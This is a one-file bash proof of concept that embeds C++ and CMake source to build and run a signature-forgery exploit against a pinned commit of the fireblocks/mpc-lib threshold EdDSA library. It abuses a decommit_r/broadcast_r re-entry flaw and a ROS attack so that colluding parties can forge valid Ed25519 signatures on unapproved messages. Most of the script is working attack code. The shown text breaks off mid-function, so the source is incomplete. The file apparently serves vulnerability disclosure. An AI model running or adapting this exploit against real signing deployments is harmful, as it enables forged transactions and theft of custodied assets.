#!/usr/bin/env bash
# ============================================================================================
#  ONE-FILE END-TO-END PoC — fireblocks/mpc-lib, asymmetric EdDSA (n >= 3)
#
#  Re-entering decommit_r -> broadcast_r AFTER broadcast_r (same txid) breaks commit-before-
#  reveal and lets a coalition of n - 1 parties (a malicious server + the malicious client)
#  forge a valid RFC 8032 Ed25519 signature on a message the honest server never approved —
#  with 0 aborts on the honest server, which ends the session normally.
#
#  Target : https://github.com/fireblocks/mpc-lib  commit 00ae08b7f1bdbb887aedece384aca2f942aae432
#           src/common/cosigner/asymmetric_eddsa_cosigner_server.cpp
#             L292  broadcast_r() deletes the stored commitments in the middle of the session
#             L221  decommit_r() re-checks "my" commitment against the ALREADY MUTATED R
#             L229  decommit_r() stores commitments for the txid again  -> accepted
#
#  This file is self-contained: the PoC (C++ source + CMakeLists) is embedded below. Running it
#  does everything:
#    [1/3] fetch the repository at the exact commit (or use --repo DIR) and verify the commit
#          and a clean working tree — the library is NOT modified
#    [2/3] configure + build the unmodified library and the PoC   (needs git, cmake, a C/C++
#          compiler and OpenSSL development files — the repository's own prerequisites)
#    [3/3] run the PoC
#
#  What the PoC runs: one genuine 3-of-3 Ed25519 CMP key (honest server A = 11 running the stock
#  library, malicious server B = 12, malicious client C = 12345678) and ONE preprocessing batch.
#    run 1  attack: unapproved message under the APPROVED account       -> forged signature VALID
#    run 2  attack: unapproved message under the MASTER key             -> forged signature VALID
#    run 3  attack: unapproved message under a NEVER-APPROVED account   -> forged signature VALID
#    run 4  attack: approved account, EDDSA_KECCAK challenge variant    -> VALID (mpc-lib's own
#              verifier only: OpenSSL has no verifier for this non-standard variant)
#    run 5  control: identical to run 1 but WITHOUT the re-entry        -> INVALID, as it must be
#    run 6  precondition: the same re-entry against a store that PERMANENTLY refuses a second
#              commitments store for a txid  -> blocked by that store (the library itself does not
#              block it: its own commitment check accepts the forged re-commitment)
#  Each attack run is one 253-block signing transaction. Runs 1-3 are verified with OpenSSL
#  EVP_DigestVerify, independent of mpc-lib. Every run also reports the honest server's
#  exception count and ERROR/FATAL log-line count (0 and 0).
#
#  usage:  bash poc_f19_asym_eddsa_reentry_ros_forgery.sh [options] [-- <poc options>]
#    --repo DIR      use an existing checkout (must be at the pinned commit and clean)
#    --build DIR     build directory to use/create (default: a temporary one)
#    --jobs N        parallel build jobs (default: all cores)
#    --keep          keep the temporary directory (source checkout, logs)
#    --emit-cpp F    write the embedded PoC source to F and exit
#    -h, --help      this text
#    poc options:      --only <1..6>     --verbose
#  exit code:  0 = every check passed   |   1 = a check failed   |   2 = setup error
# ============================================================================================

set -euo pipefail

REPO_URL="https://github.com/fireblocks/mpc-lib.git"
COMMIT="00ae08b7f1bdbb887aedece384aca2f942aae432"

die() { printf '\nSETUP ERROR: %s\n' "$*" >&2; exit 2; }
show_log() { printf '\n----- last lines of %s -----\n' "$1" >&2; tail -n "$2" "$1" >&2; }

REPO="" ; BUILD="" ; EMIT="" ; JOBS="" ; KEEP=0
POC_ARGS=()
while [ $# -gt 0 ]; do
    case "$1" in
        --repo)     [ $# -ge 2 ] || die "--repo needs a directory"     ; REPO="$2"  ; shift 2 ;;
        --build)    [ $# -ge 2 ] || die "--build needs a directory"    ; BUILD="$2" ; shift 2 ;;
        --jobs)     [ $# -ge 2 ] || die "--jobs needs a number"        ; JOBS="$2"  ; shift 2 ;;
        --keep)     KEEP=1 ; shift ;;
        --emit-cpp) [ $# -ge 2 ] || die "--emit-cpp needs a file path" ; EMIT="$2" ; shift 2 ;;
        -h|--help)  awk 'NR > 1 && /^#/ { sub(/^#( |$)/, ""); print; next } NR > 1 { exit }' "$0" ; exit 0 ;;
        --)         shift ; while [ $# -gt 0 ]; do POC_ARGS+=("$1"); shift ; done ;;
        *)          POC_ARGS+=("$1") ; shift ;;
    esac
done
for tool in git cmake; do
    command -v "$tool" >/dev/null 2>&1 || die "$tool is required"
done
case "$REPO"  in /*) ;; ?*) REPO="$PWD/${REPO#./}" ;; esac      # absolute paths only
case "$BUILD" in /*) ;; ?*) BUILD="$PWD/${BUILD#./}" ;; esac

WORK="$(mktemp -d "${TMPDIR:-/tmp}/f19-poc.XXXXXX")"
[ -n "$BUILD" ] || BUILD="$WORK/build"
mkdir -p "$BUILD"
cleanup() {
    if [ "$KEEP" = 1 ]; then printf '\nkept: %s\n' "$WORK"; else rm -rf "$WORK"; fi
}
trap cleanup EXIT

printf '==============================================================================================\n'
printf ' one-file PoC - fireblocks/mpc-lib @ %s - asymmetric EdDSA: decommit_r/broadcast_r re-entry\n' "$COMMIT"
printf '==============================================================================================\n'

# ======================================================= embedded CMakeLists.txt ==============
mkdir -p "$BUILD/poc-src"
# (the embedded files are written to *.tmp and only moved into place when their content differs,
#  so that reusing a --build directory does not trigger needless recompilation)
cat > "$BUILD/poc-src/CMakeLists.txt.tmp" <<'__F19_EMBEDDED_CMAKE__'
cmake_minimum_required(VERSION 3.13)
project(f19_poc LANGUAGES C CXX)

if(NOT MPC_LIB_SRC)
    message(FATAL_ERROR "pass -DMPC_LIB_SRC=<path of the unmodified mpc-lib checkout>")
endif()

# Same settings as the repository's own top-level CMakeLists.txt, so that src/common is built the
# way the README builds it. The repository itself is added UNMODIFIED as a subdirectory (exactly
# as if it were the top-level project); its test-suite targets are simply not built here.
set(CMAKE_CXX_STANDARD 17)
set(CMAKE_CXX_EXTENSIONS OFF)
if(NOT TARGET OpenSSL::Crypto)
    set(OPENSSL_USE_STATIC_LIBS TRUE)
    add_compile_definitions(OPENSSL_API_COMPAT=0x10101000L)
    find_package(OpenSSL 1.1.1 REQUIRED)
endif()

add_subdirectory("${MPC_LIB_SRC}" mpc-lib)

# the PoC is linked exactly like the repository's own test executables
add_executable(poc_f19 poc_f19.cpp)
target_link_libraries(poc_f19 PRIVATE cosigner)
__F19_EMBEDDED_CMAKE__

# ======================================================= embedded PoC source =================
cat > "$BUILD/poc-src/poc_f19.cpp.tmp" <<'__F19_EMBEDDED_CPP__'
// ============================================================================================
//  PoC — asymmetric EdDSA (n >= 3): re-entering decommit_r -> broadcast_r breaks
//        commit-before-reveal and yields a 0-abort ROS forgery of a valid Ed25519 signature
//        on a message the honest server never approved
//
//  Target   : https://github.com/fireblocks/mpc-lib
//             commit 00ae08b7f1bdbb887aedece384aca2f942aae432        (library is NOT modified)
//  Defect   : src/common/cosigner/asymmetric_eddsa_cosigner_server.cpp
//               L292   broadcast_r() calls _signing_persistency.delete_commitments(txid) in the
//                      middle of the session, while the signing metadata for txid stays alive
//               L221   decommit_r() re-verifies "my" commitment against the CURRENT (already
//                      mutated) data.sig_data[i].R, and commit_to_r() is a public hash
//               L229   decommit_r() calls store_commitments(txid, ...) a second time -> accepted,
//                      because L292 has just deleted the stored commitments
//             include/cosigner/asymmetric_eddsa_cosigner_server.h:26-29   (no phase state)
//
//  PARTIES (SECURITY-MODEL.md §1.1, single honest party)
//    A  honest server, id 11    : stock asymmetric_eddsa_cosigner_server, compliant platform,
//                                 the repo's own persistency mock semantics (CREATE_ONCE
//                                 commitments, single-use presigning slots)
//    B  malicious server, id 12   \   a coalition of n - 1 = 2. They hold nothing but their OWN
//    C  malicious client, 12345678  /  key shares, and call A's public API in the order they choose.
//
//  WHAT THIS PROVES. Runs 1-4 are attacks (one 253-block signing transaction = one forgery each),
//  run 5 is the causal control, run 6 shows the one precondition.
//    1. A approves 253 benign blocks on an account (policy check in on_start_signing). The
//       account is non-hardened ({44,501,0,0,0}, like the repo's own tests, which sign on
//       {44,0,0,0,0}): stock get_eddsa_signature() cannot verify hardened paths even when
//       everything is honest (the PoC shows this explicitly).
//    2. Ordinary commit-before-reveal: decommit_r #1 reveals A's nonces, broadcast_r #1 runs.
//       The two replays the repo's own test suite asserts ARE rejected are shown rejected:
//       decommit_r -> decommit_r  and  broadcast_r -> broadcast_r.
//    3. decommit_r AFTER broadcast_r on the same txid is ACCEPTED                    <== the bug
//    4. broadcast_r #2 is ACCEPTED: post-reveal nonce offsets are injected into A's stored R
//       while A's secret nonces k_A,j are untouched.
//    5. ROS (Benhamouda et al., EUROCRYPT 2021) over the 253 sessions, then ONE broadcast_si.
//    6. The coalition assembles (R*, s*) on an unapproved message. It verifies under the target
//       public key with OpenSSL EVP_DigestVerify (independent of mpc-lib).
//    7. A finishes the session normally: get_eddsa_signature validates all 253 approved
//       signatures. Across the whole run A sees 0 exceptions and 0 ERROR/FATAL log lines.
//    8. Control: the identical transaction WITHOUT the re-entry. A behaves the same; the
//       identical assembly does NOT verify. The forgery is caused by the re-entry.
//    9. Precondition, made explicit: the re-entry needs decommit_r to store commitments for the
//       txid a second time. A's store above follows the repo's own mock (refuse only while
//       commitments for the txid exist), so it succeeds because the library itself deleted the
//       first set. Against a store that PERMANENTLY refuses a second store for a txid the
//       re-entry is blocked at the persistency layer. The last run shows this.
//
//  Targets of the four attack runs: approved account / master key / never-approved account /
//  approved account with the EDDSA_KECCAK challenge. For the last one only mpc-lib's verifier
//  exists (it is not standard Ed25519), so no OpenSSL check is recorded for run 4.
//
//  STANDALONE BUILD (against a build of the unmodified repo):
//     c++ -std=c++17 -O2 -pthread poc_f19.cpp -I<repo>/include -I<build>/src/common \
//         -L<build>/src/common -lcosigner -Wl,-rpath,<abs build>/src/common \
//         <OpenSSL include/lib flags> -lcrypto
//  EXIT CODE  0 = every check passed (forgery reproduced, control does not verify)
//              1 = a check failed      2 = harness error / usage
//  OPTIONS    --only <1..6>    --verbose
// ============================================================================================

#include <algorithm>
#include <array>
#include <chrono>
#include <cstdarg>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <map>
#include <memory>
#include <optional>
#include <set>
#include <shared_mutex>
#include <string>
#include <vector>

#include <openssl/bn.h>
#include <openssl/evp.h>
#include <openssl/rand.h>
#include <openssl/sha.h>

#include "cosigner/cosigner_exception.h"
#include "cosigner/cmp_setup_service.h"
#include "cosigner/platform_service.h"
#include "cosigner/mpc_globals.h"
#include "cosigner/asymmetric_eddsa_cosigner_server.h"
#include "blockchain/mpc/hd_derive.h"
#include "crypto/elliptic_curve_algebra/elliptic_curve256_algebra.h"
#include "crypto/ed25519_algebra/ed25519_algebra.h"
#include "logging/logging_t.h"

using namespace fireblocks::common::cosigner;

namespace
{

const std::string TENANT_ID("f19-poc-tenant");

// same ids as the "3/3" section of test/cosigner/eddsa_offline_test.cpp
constexpr uint64_t CLIENT_ID = 12345678, SERVER_A = 11, SERVER_B = 12;

// Ed25519 order L = 2^252 + 27742317777372353535851937790883648493 < 2^253, so 253 concurrent
// nonces are enough for the ROS attack; 253 <= MAX_BLOCKS_TO_SIGN (1000).
constexpr size_t ROS_BLOCKS = 253;

// The account the honest party's owner actually uses. It is non-hardened, like the path the
// repo's own test suite signs on (test/cosigner/eddsa_offline_test.cpp: {44, 0, 0, 0, 0}). Stock
// get_eddsa_signature() derives with the public-only BIP-32 routine, which rejects hardened
// indexes, so a hardened path would make the honest party's final verification fail even with
// no attack present (shown explicitly below). Not an attack effect; just how the library is.
const std::vector<uint32_t> APPROVED_PATH{44, 501, 0, 0, 0};
// an account that was never approved
const std::vector<uint32_t> OTHER_PATH{44, 501, 7, 0, 0};

using Pt32 = std::array<uint8_t, 32>;     // compressed Ed25519 point
using Sc32 = std::array<uint8_t, 32>;     // scalar

// ------------------------------------------------------------------ reporting ---------------
struct Check { std::string id; bool pass; };
struct PartyStats { int calls = 0, aborts = 0, error_logs = 0, fatal_logs = 0; };

static bool g_verbose = false;
static std::vector<Check> g_checks;
static bool g_in_call = false, g_echo = false;
static int g_err = 0, g_fatal = 0, g_validated = 0;
static std::string g_party;

static std::string vfmt(const char* format, va_list ap)
{
    char buf[8192];
    vsnprintf(buf, sizeof(buf), format, ap);
    return buf;
}
static std::string fmt(const char* format, ...) __attribute__((format(printf, 1, 2)));
static std::string fmt(const char* format, ...)
{
    va_list ap;
    va_start(ap, format);
    const std::string line = vfmt(format, ap);
    va_end(ap);
    return line;
}
static void out(const char* format, ...) __attribute__((format(printf, 1, 2)));
static void out(const char* format, ...)
{
    va_list ap;
    va_start(ap, format);
    const std::string line = vfmt(format, ap);
    va_end(ap);
    fputs(line.c_str(), stdout);
}

static void fatal(const char* what)
{
    out("\nHARNESS ERROR: %s\n", what);
    std::exit(2);
}
#define MUST(cond, what) do { if (!(cond)) fatal(what); } while (0)

static void record(const std::string& id, bool pass)
{
    g_checks.push_back({id, pass});
    out("    [%s] %s\n", pass ? "PASS" : "FAIL", id.c_str());
}

// The library's official log hook: counts the ERROR/FATAL lines it emits while the honest
// party's call is in flight, and counts its "Signature validated" lines.
static void log_cb(int level, const char*, int, const char*, const char* message, void*)
{
    const bool bad = level >= COSIGNER_LOG_LEVEL_ERROR;
    if (g_in_call)
    {
        if (bad) { if (level >= COSIGNER_LOG_LEVEL_FATAL) ++g_fatal; else ++g_err; }
        else if (message && strncmp(message, "Signature validated for block", 29) == 0) ++g_validated;
    }
    if (message && g_verbose && g_in_call && g_echo)
        out("          . library log: %s\n", message);
}

// ------------------------------------------------------------------ small helpers ----------
static std::string hex(const uint8_t* p, size_t n)
{
    static const char* d = "0123456789abcdef";
    std::string s;
    s.reserve(2 * n);
    for (size_t i = 0; i < n; ++i) { s.push_back(d[p[i] >> 4]); s.push_back(d[p[i] & 15]); }
    return s;
}
static std::string hex(const Pt32& a) { return hex(a.data(), a.size()); }              // points and scalars

static std::vector<uint8_t> bytes(const char* str) { return std::vector<uint8_t>((const uint8_t*)str, (const uint8_t*)str + strlen(str)); }

static const char* B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";
static std::string base58(const uint8_t* data, size_t n)      // Solana-style address rendering (context only)
{
    std::vector<uint8_t> digits;
    for (size_t i = 0; i < n; ++i)
    {
        uint32_t carry = data[i];
        for (auto& d : digits) { carry += ((uint32_t)d) << 8; d = (uint8_t)(carry % 58); carry /= 58; }
        while (carry) { digits.push_back((uint8_t)(carry % 58)); carry /= 58; }
    }
    std::string s;
    for (size_t i = 0; i < n && data[i] == 0; ++i) s.push_back('1');
    for (auto it = digits.rbegin(); it != digits.rend(); ++it) s.push_back(B58[*it]);
    return s;
}

// ------------------------------------------------------------------ curve / scalar helpers --
using EdPtr = std::unique_ptr<ed25519_algebra_ctx_t, void (*)(ed25519_algebra_ctx_t*)>;
using AlgPtr = std::unique_ptr<elliptic_curve256_algebra_ctx_t, void (*)(elliptic_curve256_algebra_ctx_t*)>;
static const EdPtr g_ed(ed25519_algebra_ctx_new(), ed25519_algebra_ctx_free);
static const AlgPtr g_alg(elliptic_curve256_new_ed25519_algebra(), elliptic_curve256_algebra_ctx_free);

static inline ed25519_point_t* P(Pt32& p) { return (ed25519_point_t*)p.data(); }
static inline const ed25519_point_t* P(const Pt32& p) { return (const ed25519_point_t*)p.data(); }
static inline ed25519_scalar_t* S(Sc32& s) { return (ed25519_scalar_t*)s.data(); }
static inline const ed25519_scalar_t* S(const Sc32& s) { return (const ed25519_scalar_t*)s.data(); }
static inline ed25519_le_scalar_t* LE(Sc32& s) { return (ed25519_le_scalar_t*)s.data(); }
static inline const ed25519_le_scalar_t* LE(const Sc32& s) { return (const ed25519_le_scalar_t*)s.data(); }

static const BIGNUM* L() { return g_alg->order_internal(g_alg.get()); }

static void gen_mul(Pt32& r, const Sc32& k) { MUST(ed25519_algebra_generator_mul(g_ed.get(), P(r), S(k)) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS, "generator_mul"); }
static void add_pt(Pt32& r, const Pt32& a, const Pt32& b) { MUST(ed25519_algebra_add_points(g_ed.get(), P(r), P(a), P(b)) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS, "add_points"); }
static void mul_pt(Pt32& r, const Pt32& p, const Sc32& k) { MUST(ed25519_algebra_point_mul(g_ed.get(), P(r), P(p), S(k)) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS, "point_mul"); }
static void rand_sc(Sc32& k) { MUST(ed25519_algebra_rand(g_ed.get(), S(k)) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS, "rand"); }
static Sc32 add_be(const Sc32& a, const Sc32& b)
{
    Sc32 r{};
    MUST(ed25519_algebra_add_scalars(g_ed.get(), S(r), a.data(), 32, b.data(), 32) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS, "add_scalars");
    return r;
}
static Sc32 be_to_le(const Sc32& be) { Sc32 r{}; MUST(ed25519_algebra_be_to_le(LE(r), S(be)) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS, "be_to_le"); return r; }
static Sc32 le_to_be(const Sc32& le) { Sc32 r{}; MUST(ed25519_algebra_le_to_be(S(r), LE(le)) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS, "le_to_be"); return r; }
// s = a * b + c (mod L), little-endian in and out
static Sc32 mul_add_le(const Sc32& a, const Sc32& b, const Sc32& c)
{
    Sc32 r{};
    MUST(ed25519_algebra_mul_add(g_ed.get(), LE(r), LE(a), LE(b), LE(c)) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS, "mul_add");
    return r;
}
// H(R || public key || message) mod L (little-endian) — the very function the honest server calls
static Sc32 hram(const Pt32& R, const Pt32& Q, const uint8_t* msg, size_t len, bool keccak)
{
    Sc32 r{};
    MUST(ed25519_calc_hram(g_ed.get(), LE(r), P(R), P(Q), msg, (uint32_t)len, keccak ? 1 : 0) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS, "calc_hram");
    return r;
}

// commit_to_r() of asymmetric_eddsa_cosigner.cpp:57-68 — a PUBLIC hash, no secret involved.
// Anyone can produce a commitment to any point for any player id.
static eddsa_commitment commit_to_r(const std::string& id, uint32_t index, uint64_t player_id, const Pt32& R)
{
    SHA256_CTX sha;
    SHA256_Init(&sha);
    SHA256_Update(&sha, id.c_str(), id.size());
    SHA256_Update(&sha, &index, sizeof(uint32_t));
    SHA256_Update(&sha, &player_id, sizeof(uint64_t));
    SHA256_Update(&sha, R.data(), 32);
    eddsa_commitment c{};
    SHA256_Final(c.data(), &sha);
    return c;
}

// ------------------------------------------------------------------ scalar arithmetic mod L --
struct Big
{
    BIGNUM* p = nullptr;
    Big() : p(BN_new()) { MUST(p != nullptr, "BN_new"); }
    Big(const Big& o) : p(BN_dup(o.p)) { MUST(p != nullptr, "BN_dup"); }
    Big& operator=(const Big& o) { if (this != &o) { BIGNUM* n = BN_dup(o.p); MUST(n != nullptr, "BN_dup"); BN_free(p); p = n; } return *this; }
    ~Big() { BN_free(p); }
};
static Big big(uint64_t v) { Big b; MUST(BN_set_word(b.p, v) == 1, "BN_set_word"); return b; }
static Big bn_be(const Sc32& s) { Big b; MUST(BN_bin2bn(s.data(), 32, b.p) != nullptr, "BN_bin2bn"); return b; }
static Big bn_le(const Sc32& s) { Big b; MUST(BN_lebin2bn(s.data(), 32, b.p) != nullptr, "BN_lebin2bn"); return b; }
static Sc32 to_be(const BIGNUM* x) { Sc32 s{}; MUST(BN_bn2binpad(x, s.data(), 32) == 32, "BN_bn2binpad"); return s; }
static Sc32 to_le(const BIGNUM* x) { Sc32 s{}; MUST(BN_bn2lebinpad(x, s.data(), 32) == 32, "BN_bn2lebinpad"); return s; }

template <class Op>
static Big modbin(Op op, const Big& a, const Big& b)
{
    Big r;
    BN_CTX* c = BN_CTX_new();
    MUST(c != nullptr && op(r.p, a.p, b.p, L(), c) == 1, "mod arithmetic");
    BN_CTX_free(c);
    return r;
}
static Big add(const Big& a, const Big& b) { return modbin(BN_mod_add, a, b); }
static Big sub(const Big& a, const Big& b) { return modbin(BN_mod_sub, a, b); }
static Big mul(const Big& a, const Big& b) { return modbin(BN_mod_mul, a, b); }
static Big inv(const Big& a)
{
    Big r;
    BN_CTX* c = BN_CTX_new();
    MUST(c != nullptr && BN_mod_inverse(r.p, a.p, L(), c) != nullptr, "BN_mod_inverse");
    BN_CTX_free(c);
    return r;
}
static Big pow2(int j) { Big r; MUST(j <= 252 && BN_set_bit(r.p, j) == 1, "BN_set_bit"); return r; }   // 2^j < L

// ------------------------------------------------------------------ compliant key persistency --
// Same semantics as the repository's own test/cosigner/setup_test.cpp mock.
class Store final : public cmp_setup_service::setup_key_persistency
{
public:
    bool key_exist(const std::string& key_id) const override
    {
        std::shared_lock<std::shared_mutex> l(_m);
        return _keys.count(key_id) != 0;
    }
    void load_key(const std::string& key_id, cosigner_sign_algorithm& algorithm, elliptic_curve256_scalar_t& private_key) const override
    {
        std::shared_lock<std::shared_mutex> l(_m);
        const auto it = _keys.find(key_id);
        if (it == _keys.end()) throw cosigner_exception(cosigner_exception::BAD_KEY);
        memcpy(private_key, it->second.share, sizeof(private_key));
        algorithm = it->second.algorithm;
    }
    const std::string get_tenantid_from_keyid(const std::string&) const override { return TENANT_ID; }
    void load_key_metadata(const std::string& key_id, cmp_key_metadata& metadata, bool) const override
    {
        std::shared_lock<std::shared_mutex> l(_m);
        const auto it = _keys.find(key_id);
        if (it == _keys.end()) throw cosigner_exception(cosigner_exception::BAD_KEY);
        if (!it->second.metadata) throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
        metadata = *it->second.metadata;
    }
    void load_auxiliary_keys(const std::string& key_id, auxiliary_keys& aux) const override
    {
        std::shared_lock<std::shared_mutex> l(_m);
        const auto it = _keys.find(key_id);
        if (it == _keys.end()) throw cosigner_exception(cosigner_exception::BAD_KEY);
        aux = it->second.aux;
    }
    void store_key(const std::string& key_id, cosigner_sign_algorithm algorithm, const elliptic_curve256_scalar_t& private_key, uint64_t) override
    {
        std::unique_lock<std::shared_mutex> l(_m);
        auto& info = _keys[key_id];
        memcpy(info.share, private_key, sizeof(info.share));
        info.algorithm = algorithm;
    }
    void store_key_metadata(const std::string& key_id, const cmp_key_metadata& metadata, bool allow_override) override
    {
        std::unique_lock<std::shared_mutex> l(_m);
        auto& info = _keys[key_id];
        if (!allow_override && info.metadata) throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
        info.metadata = metadata;
    }
    void store_auxiliary_keys(const std::string& key_id, const auxiliary_keys& aux) override
    {
        std::unique_lock<std::shared_mutex> l(_m);
        _keys[key_id].aux = aux;
    }
    void store_keyid_tenant_id(const std::string&, const std::string&) override {}
    void store_setup_data(const std::string& key_id, const setup_data& metadata, bool) override
    {
        std::unique_lock<std::shared_mutex> l(_m);
        _setup_data[key_id] = metadata;
    }
    void load_setup_data(const std::string& key_id, setup_data& metadata) override
    {
        std::shared_lock<std::shared_mutex> l(_m);
        const auto it = _setup_data.find(key_id);
        if (it == _setup_data.end()) throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
        metadata = it->second;
    }
    void store_setup_commitments(const std::string& key_id, const std::map<uint64_t, commitment>& commitments) override
    {
        std::unique_lock<std::shared_mutex> l(_m);
        if (_commitments.count(key_id)) throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);   // CREATE_ONCE
        _commitments[key_id] = commitments;
    }
    void load_setup_commitments(const std::string& key_id, std::map<uint64_t, commitment>& commitments) override
    {
        std::shared_lock<std::shared_mutex> l(_m);
        commitments = _commitments[key_id];
    }
    void delete_temporary_key_data(const std::string& key_id, bool delete_key) override
    {
        std::unique_lock<std::shared_mutex> l(_m);
        _setup_data.erase(key_id);
        _commitments.erase(key_id);
        if (delete_key) _keys.erase(key_id);
    }
    // read back a party's OWN share (used for the coalition's shares and by the harness for display)
    bool share_at_rest(const std::string& key_id, elliptic_curve256_scalar_t& s) const
    {
        std::shared_lock<std::shared_mutex> l(_m);
        const auto it = _keys.find(key_id);
        if (it == _keys.end()) return false;
        memcpy(s, it->second.share, sizeof(s));
        return true;
    }
    bool metadata_at_rest(const std::string& key_id, cmp_key_metadata& md) const
    {
        std::shared_lock<std::shared_mutex> l(_m);
        const auto it = _keys.find(key_id);
        if (it == _keys.end() || !it->second.metadata) return false;
        md = *it->second.metadata;
        return true;
    }

private:
    struct KeyInfo
    {
        cosigner_sign_algorithm algorithm = ECDSA_SECP256K1;
        elliptic_curve256_scalar_t share{};
        std::optional<cmp_key_metadata> metadata;
        auxiliary_keys aux;
    };
    mutable std::shared_mutex _m;
    std::map<std::string, KeyInfo> _keys;
    std::map<std::string, setup_data> _setup_data;
    std::map<std::string, std::map<uint64_t, commitment>> _commitments;
};

// ------------------------------------------------------------------ compliant signing persistency
// Verbatim semantics of server_persistency in test/cosigner/eddsa_offline_test.cpp:127-215:
//   * store_commitments is CREATE_ONCE (a second store for the same txid throws)
//   * presigning slots are single-use (load zeroes the slot)
//   * one preprocessed array per key
// Additions: read-only counters used as evidence, and an optional strict mode for the precondition
// run (tombstone_txids). With the default argument this class behaves exactly like the mock.
class ServerStore final : public asymmetric_eddsa_cosigner_server::signing_persistency
{
public:
    // tombstone_txids = true models a store that PERMANENTLY refuses a second commitments store
    // for a txid. That is stricter than the repository's own mock, which refuses only while
    // commitments for the txid exist. Used by the precondition run only.
    explicit ServerStore(bool tombstone_txids = false) : _tombstone(tombstone_txids) {}

    void create_preprocessed_data(const std::string& key_id, uint64_t size) override
    {
        std::unique_lock lock(_mutex);
        if (_preprocessed_data.find(key_id) != _preprocessed_data.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        _preprocessed_data.emplace(key_id, std::vector<eddsa_commitment>(size));
    }
    void store_preprocessed_data(const std::string& key_id, uint64_t index, const eddsa_commitment& R_commitment) override
    {
        std::unique_lock lock(_mutex);
        const auto it = _preprocessed_data.find(key_id);
        if (it == _preprocessed_data.end()) throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        if (index >= it->second.size()) throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        it->second[index] = R_commitment;
    }
    void load_preprocessed_data(const std::string& key_id, uint64_t index, eddsa_commitment& R_commitment) override
    {
        static uint8_t ZERO[sizeof(ed25519_scalar_t)] = {0};
        std::unique_lock lock(_mutex);
        const auto it = _preprocessed_data.find(key_id);
        if (it == _preprocessed_data.end()) throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        if (index >= it->second.size() || memcmp(it->second[index].data(), ZERO, sizeof(commitments_sha256_t)) == 0)
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        R_commitment = it->second[index];
        memset(it->second[index].data(), 0, sizeof(commitments_sha256_t));      // single use
        ++_loads;
    }
    void delete_preprocessed_data(const std::string& key_id) override
    {
        std::unique_lock lock(_mutex);
        _preprocessed_data.erase(key_id);
    }
    void store_commitments(const std::string& txid, const std::map<uint64_t, std::vector<eddsa_commitment>>& commitments) override
    {
        std::unique_lock lock(_mutex);
        if (_commitments.find(txid) != _commitments.end() || (_tombstone && _ever_stored.count(txid)))
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);   // CREATE_ONCE
        _commitments[txid] = commitments;
        ++_stores[txid];
        _ever_stored.insert(txid);
    }
    void load_commitments(const std::string& txid, std::map<uint64_t, std::vector<eddsa_commitment>>& commitments) override
    {
        std::shared_lock lock(_mutex);
        const auto it = _commitments.find(txid);
        if (it == _commitments.end()) throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        commitments = it->second;
    }
    void delete_commitments(const std::string& txid) override
    {
        std::unique_lock lock(_mutex);
        _commitments.erase(txid);
    }
    void store_signing_data(const std::string& txid, const asymmetric_eddsa_signing_metadata& data, bool update) override
    {
        std::unique_lock lock(_mutex);
        if (!update && _signing_metadata.find(txid) != _signing_metadata.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        _signing_metadata[txid] = data;
    }
    void load_signing_data(const std::string& txid, asymmetric_eddsa_signing_metadata& data) override
    {
        std::shared_lock lock(_mutex);
        const auto it = _signing_metadata.find(txid);
        if (it == _signing_metadata.end()) throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        data = it->second;
    }
    void delete_signing_data(const std::string& txid) override
    {
        std::unique_lock lock(_mutex);
        _signing_metadata.erase(txid);
    }

    // evidence (read-only)
    int commitment_stores(const std::string& txid) const { std::shared_lock lock(_mutex); const auto it = _stores.find(txid); return it == _stores.end() ? 0 : it->second; }
    bool has_commitments(const std::string& txid) const { std::shared_lock lock(_mutex); return _commitments.count(txid) != 0; }
    bool has_signing_data(const std::string& txid) const { std::shared_lock lock(_mutex); return _signing_metadata.count(txid) != 0; }
    int presign_loads() const { std::shared_lock lock(_mutex); return _loads; }
    bool stored_R(const std::string& txid, size_t index, Pt32& out_) const
    {
        std::shared_lock lock(_mutex);
        const auto it = _signing_metadata.find(txid);
        if (it == _signing_metadata.end() || index >= it->second.sig_data.size()) return false;
        memcpy(out_.data(), it->second.sig_data[index].R.data, 32);
        return true;
    }

private:
    const bool _tombstone;
    std::set<std::string> _ever_stored;
    mutable std::shared_mutex _mutex;
    std::map<std::string, std::map<uint64_t, std::vector<eddsa_commitment>>> _commitments;
    std::map<std::string, asymmetric_eddsa_signing_metadata> _signing_metadata;
    std::map<std::string, std::vector<eddsa_commitment>> _preprocessed_data;
    std::map<std::string, int> _stores;
    int _loads = 0;
};

// ------------------------------------------------------------------ compliant platform ------
class Platform final : public platform_service
{
public:
    Platform(uint64_t id) : _id(id) {}

    void gen_random(size_t len, uint8_t* buf) const override
    {
        if (RAND_bytes(buf, (int)len) != 1) throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
    }
    const std::string get_current_tenantid() const override { return TENANT_ID; }
    uint64_t get_id_from_keyid(const std::string&) const override { return _id; }
    uint64_t now_msec() const override
    {
        return (uint64_t)std::chrono::duration_cast<std::chrono::milliseconds>(std::chrono::steady_clock::now().time_since_epoch()).count();
    }

    // The library's policy point (platform_service.h: "this function should throw exception if the
    // signing request is not authorized"): every (message, derivation path) must have been
    // approved by this party's owner.
    void on_start_signing(const std::string&, const std::string&, const signing_data& data, const std::string&,
                          const std::set<std::string>&, const signing_type) override
    {
